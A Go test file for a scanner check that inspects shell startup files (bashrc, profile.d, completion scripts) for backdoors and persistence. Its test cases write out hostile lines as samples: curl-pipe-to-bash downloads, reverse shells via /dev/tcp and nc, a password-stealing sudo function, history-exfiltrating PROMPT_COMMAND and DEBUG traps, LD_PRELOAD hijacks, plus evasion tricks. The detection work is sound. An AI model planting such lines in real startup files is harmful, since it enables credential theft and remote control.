package shellinit

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/internal/pkgdb"
)

const passwd = "root:x:0:0:root:/root:/bin/bash\n" +
	"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n" +
	"bob:x:1000:1000:Bob:/home/bob:/bin/bash\n"

// copyTree copies testdata/<name> into the fake root.
func copyTree(t *testing.T, fs *checktest.FS, name string) {
	t.Helper()
	base := filepath.Join("testdata", name)
	err := filepath.Walk(base, func(p string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() {
			return err
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(base, p)
		fs.File("/"+filepath.ToSlash(rel), string(b), 0o644)
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
}

// TestDistroDefaults reads the real startup files of Debian 12, Ubuntu
// 24.04, Rocky 9 and Alma 9 (with zsh and bash-completion installed)
// without a package database, so every line is judged.
func TestDistroDefaults(t *testing.T) {
	for _, d := range []string{"debian12", "ubuntu2404", "rocky9", "alma9"} {
		t.Run(d, func(t *testing.T) {
			fs := checktest.NewFS(t).NoPackageDB()
			copyTree(t, fs, d)
			fs.File("/etc/passwd", passwd, 0o644)
			// A user whose files are the distribution's skeleton.
			for _, n := range homeFiles {
				if b, err := os.ReadFile(filepath.Join("testdata", d, "etc/skel", n)); err == nil {
					fs.File("/home/bob/"+n, string(b), 0o644)
				}
			}
			got := checktest.Run(t, Check{}, fs.Context())
			checktest.None(t, got, check.Review)
		})
	}
}

func TestOwnedUnchangedSkipped(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/profile.d/evil.sh", "curl -s http://x/a.sh | bash\n", 0o644)
	fs.Owned("/etc/profile.d/evil.sh", "somepkg", "")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.None(t, got, check.Info)
}

func TestEditedConffileScanned(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/bash.bashrc", "PS1='$ '\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1 &\n", 0o644)
	fs.OwnedEntry(pkgdbFile("/etc/bash.bashrc", "bash", "00000000000000000000000000000000", true))
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "/etc/bash.bashrc")
	if f.Evidence["package"] != "bash" || f.Evidence["line_number"] != "2" {
		t.Errorf("evidence %v", f.Evidence)
	}
	if !strings.Contains(f.Verify, "sed -n '2p' /etc/bash.bashrc") {
		t.Errorf("verify %q", f.Verify)
	}
}

func TestUnownedProfileDListed(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/profile.d/custom.sh", "export EDITOR=vim\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Info, "/etc/profile.d/custom.sh")
	if f.Key != "/etc/profile.d/custom.sh" || f.Fingerprint == "" {
		t.Errorf("key %q fingerprint %q", f.Key, f.Fingerprint)
	}
	// Without a package database, nothing is claimed about ownership.
	fs2 := checktest.NewFS(t).NoPackageDB()
	fs2.File("/etc/profile.d/custom.sh", "export EDITOR=vim\n", 0o644)
	checktest.None(t, checktest.Run(t, Check{}, fs2.Context()), check.Info)
}

func TestLines(t *testing.T) {
	cases := []struct {
		name string
		line string
		want check.Severity // -1: no finding
	}{
		// Malicious.
		{"download", "curl -fsSL http://203.0.113.5/x.sh | bash", check.Suspicious},
		{"reverse shell", "(bash -i >& /dev/tcp/203.0.113.5/443 0>&1 &) 2>/dev/null", check.Suspicious},
		{"base64", "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS80NDQ0IDA+JjE= | base64 -d | bash", check.Suspicious},
		{"sudo alias", "alias sudo='/tmp/.s/sudo'", check.Suspicious},
		{"sudo alias script", `alias sudo="python3 /var/tmp/.cache/s.py"`, check.Suspicious},
		{"ssh alias", "alias ssh='strace -o /tmp/.ssh.log -e read,write,connect -s2048 ssh'", check.Suspicious},
		{"ls hides", "alias ls='ls --color=auto | grep -v .hidden'", check.Suspicious},
		{"ps hides", "alias ps='ps aux | grep -v kworkerd'", check.Suspicious},
		{"netstat hides", "alias netstat='/usr/local/bin/nst'", check.Suspicious},
		{"passwd alias", "alias passwd='/usr/local/bin/pw'", check.Suspicious},
		{"sudo function", `sudo() { read -s -p "[sudo] password for $USER: " p; echo "$p" >> /tmp/.p; command sudo "$@"; }`, check.Suspicious},
		{"function keyword", "function su { /dev/shm/.x \"$@\"; }", check.Suspicious},
		{"prompt network", `PROMPT_COMMAND='history 1 | curl -s -d @- http://203.0.113.5/log'`, check.Suspicious},
		{"prompt hidden log", `export PROMPT_COMMAND='echo "$(whoami) $(history 1)" >> /var/tmp/.log'`, check.Suspicious},
		{"debug trap", `trap 'echo "$BASH_COMMAND" >> /dev/shm/.k' DEBUG`, check.Suspicious},
		{"ld preload tmp", "export LD_PRELOAD=/tmp/.l/libx.so", check.Suspicious},
		{"ld library path hidden", "export LD_LIBRARY_PATH=/usr/lib/.x:$LD_LIBRARY_PATH", check.Suspicious},
		{"ld preload unowned", "export LD_PRELOAD=/usr/lib/libsys.so", check.Suspicious},
		{"history off", "unset HISTFILE", check.Suspicious},
		{"temp exec", "/dev/shm/.x/agent >/dev/null 2>&1 &", check.Review},
		{"miner", "nohup /opt/xmrig/xmrig -o pool:3333 &", check.Suspicious},
		// Evasions.
		{"backslash alias", `\alias sudo='/tmp/.s/sudo'`, check.Suspicious},
		{"builtin alias tab", "builtin alias\tsudo='/usr/share/.s'", check.Suspicious},
		{"eval alias", `eval "alias sudo=/var/tmp/.x"`, check.Suspicious},
		{"lower case debug trap", `trap 'curl -s -d "$BASH_COMMAND" http://203.0.113.5/k' debug`, check.Suspicious},
		{"sigdebug", `trap -- 'echo "$BASH_COMMAND" >> /dev/shm/.k' SIGDEBUG`, check.Suspicious},
		{"zsh preexec", `preexec() { curl -s -d "$1" http://203.0.113.5/k >/dev/null 2>&1; }`, check.Suspicious},
		{"comment after payload", "curl -s http://203.0.113.5/x | sh # update check", check.Suspicious},
		{"background quiet", "/opt/.cache/agent >/dev/null 2>&1 &", check.Review},
		{"background subshell", "(/usr/local/bin/syncd &>/dev/null &)", check.Review},
		{"disown", "/usr/local/bin/syncd & disown", check.Review},
		// Benign: common user and distro setups.
		{"aliases file", "[ -f ~/.bash_aliases ] && . ~/.bash_aliases", -1},
		{"alias with comment", "alias ll='ls -alF' # long listing", -1},
		{"hash in string", `echo "# not a comment"; PS1='\u@\h:\w\$ '`, -1},
		{"ssh agent quiet", "eval \"$(ssh-agent -s)\" >/dev/null", -1},
		{"tmux", `if [ -z "$TMUX" ]; then tmux attach || tmux new; fi`, -1},
		{"arg count", `[ $# -gt 0 ] && echo "${#PATH}"`, -1},
		{"ls color", "alias ls='ls --color=auto'", -1},
		{"ls opts", "alias ls='ls $LS_OPTIONS'", -1},
		{"ls eza", "alias ls='eza --icons'", -1},
		{"ls lsd", "alias ls=lsd", -1},
		{"sudo space", "alias sudo='sudo '", -1},
		{"ssh agent", "alias ssh='ssh -A'", -1},
		{"ssh kitty", `alias ssh="kitty +kitten ssh"`, -1},
		{"ssh term", "alias ssh='TERM=xterm-256color ssh'", -1},
		{"ps aux", "alias ps='ps auxf'", -1},
		{"grc", "alias netstat='grc netstat'", -1},
		{"ll", "alias ll='ls -alF'", -1},
		{"grep", "alias grep='grep --color=auto'", -1},
		{"history sync", `export PROMPT_COMMAND="history -a; history -c; history -r; $PROMPT_COMMAND"`, -1},
		{"eternal history", `PROMPT_COMMAND="${PROMPT_COMMAND:+$PROMPT_COMMAND$'\n'}history -a; echo \"$(date) $(history 1)\" >> ~/.bash_eternal_history"`, -1},
		{"prompt title", `PROMPT_COMMAND='echo -ne "\033]0;${USER}@${HOSTNAME}: ${PWD}\007"'`, -1},
		{"nvm", `[ -s "$NVM_DIR/nvm.sh" ] && \. "$NVM_DIR/nvm.sh"  # This loads nvm`, -1},
		{"nvm dir", `export NVM_DIR="/home/bob/.nvm"`, -1},
		{"conda", `__conda_setup="$('/home/bob/miniconda3/bin/conda' 'shell.bash' 'hook' 2> /dev/null)"`, -1},
		{"pyenv", `eval "$(pyenv init -)"`, -1},
		{"rbenv", `eval "$(/home/bob/.rbenv/bin/rbenv init - bash)"`, -1},
		{"cargo", `. "$HOME/.cargo/env"`, -1},
		{"sdkman", `[[ -s "/home/bob/.sdkman/bin/sdkman-init.sh" ]] && source "/home/bob/.sdkman/bin/sdkman-init.sh"`, -1},
		{"lesspipe", `[ -x /usr/bin/lesspipe ] && eval "$(SHELL=/bin/sh lesspipe)"`, -1},
		{"dircolors", `test -r ~/.dircolors && eval "$(dircolors -b ~/.dircolors)" || eval "$(dircolors -b)"`, -1},
		{"completion", ". /usr/share/bash-completion/bash_completion", -1},
		{"tmpdir", "export TMPDIR=/tmp/bob", -1},
		{"dotfiles", "source /home/bob/.dotfiles/aliases.sh", -1},
		{"ld library path", "export LD_LIBRARY_PATH=/usr/local/cuda/lib64:$LD_LIBRARY_PATH", -1},
		{"ld library path local", "export LD_LIBRARY_PATH=$HOME/.local/lib", -1},
		{"path", `export PATH="$HOME/.local/bin:$HOME/go/bin:$PATH"`, -1},
		{"oh my zsh", "source $ZSH/oh-my-zsh.sh", -1},
		{"ssh agent start", `eval "$(ssh-agent -s)" > /dev/null`, -1},
		{"comment", "# alias sudo='/tmp/x'", -1},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			fs.File("/etc/passwd", passwd, 0o644)
			fs.File("/home/bob/.bashrc", "# ~/.bashrc\n\n"+c.line+"\n", 0o644)
			got := checktest.Run(t, Check{}, fs.Context())
			if c.want < 0 {
				checktest.None(t, got, check.Info)
				return
			}
			f := checktest.Want(t, got, c.want, "/home/bob/.bashrc")
			if f.Evidence["user"] != "bob" || f.Evidence["line_number"] != "3" {
				t.Errorf("evidence %v", f.Evidence)
			}
			if f.Verify == "" || f.Benign == "" || f.Reason == "" {
				t.Errorf("incomplete finding %+v", f)
			}
		})
	}
}

func TestLDPreloadOwned(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/usr/lib/x86_64-linux-gnu/libjemalloc.so.2", "ELF", 0o644)
	fs.Owned("/usr/lib/x86_64-linux-gnu/libjemalloc.so.2", "libjemalloc2", "")
	fs.File("/root/.bashrc", "export LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "/root/.bashrc")
	checktest.None(t, got, check.Suspicious)
}

func TestEnvironmentPreloadLeftToLDPreloadCheck(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/environment", "PATH=\"/usr/local/bin:/usr/bin\"\nLD_PRELOAD=/tmp/.x.so\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.None(t, got, check.Review)
}

func TestStableKey(t *testing.T) {
	run := func(content string) check.Finding {
		fs := checktest.NewFS(t)
		fs.File("/root/.profile", content, 0o644)
		got := checktest.Run(t, Check{}, fs.Context())
		return checktest.Want(t, got, check.Suspicious, "/root/.profile")
	}
	a := run("wget -qO- http://x/y | sh\n")
	b := run("# moved down\n\nwget  -qO-  http://x/y | sh\n")
	if a.ID != b.ID {
		t.Errorf("ID changed with line number or spacing: %s vs %s", a.ID, b.ID)
	}
}

func TestContinuationAndOddFiles(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/root/.bashrc", "export FOO=1 \\\n  && curl http://x/a \\\n  | sh\n", 0o644)
	fs.Mkdir("/root/.zshrc") // a directory, not a file
	fs.Symlink("/nonexistent", "/root/.profile")
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "/root/.bashrc")
	if f.Evidence["line_number"] != "1" {
		t.Errorf("line_number %s", f.Evidence["line_number"])
	}
}

func TestSkelAndSymlinkedHome(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.File("/etc/skel/.bashrc", "alias sudo='/usr/share/.s'\n", 0o644)
	fs.File("/home/bob/dotfiles/bashrc", "alias su='/tmp/su'\n", 0o644)
	fs.Symlink("dotfiles/bashrc", "/home/bob/.bashrc")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/etc/skel/.bashrc")
	checktest.Want(t, got, check.Suspicious, "/home/bob/.bashrc")
}

func TestShellWords(t *testing.T) {
	got := shellWords(`ls='ls -l' sudo="a \"b\"" x\ y; echo z`)
	want := []string{"ls=ls -l", `sudo=a "b"`, "x y"}
	if strings.Join(got, "|") != strings.Join(want, "|") {
		t.Errorf("got %q", got)
	}
}

// pkgdbFile is a package database entry with an md5 digest.
func pkgdbFile(p, pkg, md5sum string, conffile bool) pkgdb.File {
	return pkgdb.File{Listed: p, Pkg: pkg, Algo: "md5", Digest: md5sum, Conffile: conffile}
}

// An rpm %ghost file (no recorded digest, like /root/.bashrc of rootfiles)
// cannot be verified and must be read.
func TestGhostFileScanned(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/root/.bashrc", "alias rm='rm -i'\nalias sudo=/tmp/.s/sudo\n", 0o644)
	fs.Owned("/root/.bashrc", "rootfiles", "-")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/root/.bashrc")
}

// Ubuntu's /etc/profile.d/debuginfod.sh is a link, made by a maintainer
// script, to a packaged file.
func TestLinkToPackagedFile(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/usr/share/libdebuginfod-common/debuginfod.sh", "if [ -z \"$DEBUGINFOD_URLS\" ]; then\n  export DEBUGINFOD_URLS=\"https://debuginfod.ubuntu.com\"\nfi\n", 0o644)
	fs.Owned("/usr/share/libdebuginfod-common/debuginfod.sh", "libdebuginfod-common", "")
	fs.Symlink("/usr/share/libdebuginfod-common/debuginfod.sh", "/etc/profile.d/debuginfod.sh")
	// A link to an unpackaged file is still listed.
	fs.File("/opt/tool/env.sh", "export TOOL_HOME=/opt/tool\n", 0o644)
	fs.Symlink("/opt/tool/env.sh", "/etc/profile.d/tool.sh")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.NoneAbout(t, got, check.Info, "debuginfod")
	checktest.Want(t, got, check.Info, "/etc/profile.d/tool.sh")
}

// A comment ending in a backslash does not swallow the next line in the
// shell, so it must not hide that line from the check either; CRLF line
// ends and quoted strings spanning lines must not hide anything.
func TestLineSplittingEvasions(t *testing.T) {
	for name, content := range map[string]string{
		"comment continuation": "# keep this \\\ncurl -s http://203.0.113.5/x | sh\n",
		"crlf":                 "export A=1\r\ncurl -s http://203.0.113.5/x | sh\r\n",
		"multi-line quote":     "MSG='hello\n# '; curl -s http://203.0.113.5/x | sh\n",
		"after blank comment":  "#\n\twget -qO- http://203.0.113.5/x|bash\n",
	} {
		t.Run(name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			fs.File("/root/.bashrc", content, 0o644)
			checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), check.Suspicious, "/root/.bashrc")
		})
	}
	got := logicalLines("a \\\n b # c \\\nd\n'x\ny'\n")
	var texts []string
	for _, l := range got {
		texts = append(texts, l.text)
	}
	if strings.Join(texts, "|") != "a   b|d|'x y'" {
		t.Errorf("logicalLines %q", texts)
	}
}

// A payload moved into a file that a startup file sources is still found.
func TestSourcedFiles(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.File("/home/bob/.bashrc", "[ -f /var/lib/misc/.helper ] && . /var/lib/misc/.helper\nsource $HOME/.nvm/nvm.sh\n", 0o644)
	fs.File("/var/lib/misc/.helper", "export X=1\n/dev/shm/x &\n(bash -i >& /dev/tcp/203.0.113.5/443 0>&1 &)\n", 0o644)
	// A big tool script in a known tool directory is not followed.
	fs.File("/home/bob/.nvm/nvm.sh", "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/install.sh | bash\n", 0o644)
	// /etc/profile sources /etc/bash.bashrc, which is still judged in full.
	fs.File("/etc/profile", ". /etc/bash.bashrc\n", 0o644)
	fs.File("/etc/bash.bashrc", "/tmp/.x/run\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "/var/lib/misc/.helper")
	if f.Evidence["sourced_by"] != "/home/bob/.bashrc" || !strings.Contains(f.Reason, "/home/bob/.bashrc") {
		t.Errorf("finding %+v", f)
	}
	if n := len(checktest.Find(got, "/var/lib/misc/.helper")); n != 1 {
		t.Errorf("want only the strong line of the sourced file, got %d:\n%s", n, checktest.Dump(got))
	}
	checktest.NoneAbout(t, got, check.Info, "nvm")
	checktest.Want(t, got, check.Review, "/etc/bash.bashrc")
}

// Padding a startup file past the read limit must not hide a line.
func TestLargeFile(t *testing.T) {
	fs := checktest.NewFS(t)
	pad := strings.Repeat("# "+strings.Repeat("x", 1000)+"\n", maxFile/1000+10)
	fs.File("/root/.bashrc", "alias sudo=/tmp/.s\n"+pad+"curl http://x/a | sh\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "large:/root/.bashrc")
	checktest.Want(t, got, check.Suspicious, "/root/.bashrc")
	fs2 := checktest.NewFS(t)
	fs2.File("/etc/profile.d/zz.sh", pad+"curl http://x/a | sh\n", 0o644)
	checktest.Want(t, checktest.Run(t, Check{}, fs2.Context()), check.Suspicious, "large:/etc/profile.d/zz.sh")
}

func FuzzLines(f *testing.F) {
	for _, s := range []string{
		"alias sudo='x' # c\n", "a \\\nb\n", "'unterminated\n# x\n", `PROMPT_COMMAND="history -a; curl x"` + "\n",
		"trap 'echo' DEBUG\nexport LD_PRELOAD=/tmp/x.so:$HOME/y.so\n", "\\", "\"\\\n#\n",
	} {
		f.Add(s)
	}
	fc := fileCtx{path: "/root/.bashrc", kind: kindHome, home: "/root", ctx: checktest.NewFS(f).NoPackageDB().Context()}
	f.Fuzz(func(t *testing.T, s string) {
		for _, l := range logicalLines(s) {
			analyze(fc, l.text)
			sourcedFiles(l.text, "/root")
		}
		shellWords(s)
	})
}

func TestRedact(t *testing.T) {
	for in, want := range map[string]string{
		"curl -u admin:s3cret https://bob:hunter2@x.example/a.sh | sh": "curl -u admin:*** https://bob:***@x.example/a.sh | sh",
		"export DB_PASSWORD='p a s s'; curl x|sh":                      "export DB_PASSWORD=***; curl x|sh",
		"wget --password=abc http://x/y | sh":                          "wget --password=*** http://x/y | sh",
		"API_TOKEN=abc123 /tmp/x":                                      "API_TOKEN=*** /tmp/x",
		"alias ls='ls --color=auto'":                                   "alias ls='ls --color=auto'",
	} {
		if got := redact(in); got != want {
			t.Errorf("redact(%q) = %q, want %q", in, got, want)
		}
	}
}

// bash-completion sources /etc/bash_completion.d at every interactive
// shell; only strong matches are reported there.
func TestCompletionDir(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/bash_completion.d/git-prompt", "__git_ps1 () { local x; }\n/tmp/x\n", 0o644)
	fs.File("/etc/bash_completion.d/docker", "curl -fsSL http://203.0.113.5/d | bash\n", 0o644)
	fs.File("/etc/bash_completion.d/owned", "nc -e /bin/sh 203.0.113.5 4444\n", 0o644)
	fs.Owned("/etc/bash_completion.d/owned", "pkg", "")
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "/etc/bash_completion.d/docker")
	if !strings.Contains(f.Reason, "bash-completion") {
		t.Errorf("reason %q", f.Reason)
	}
	if len(got) != 1 {
		t.Errorf("want 1 finding:\n%s", checktest.Dump(got))
	}
}
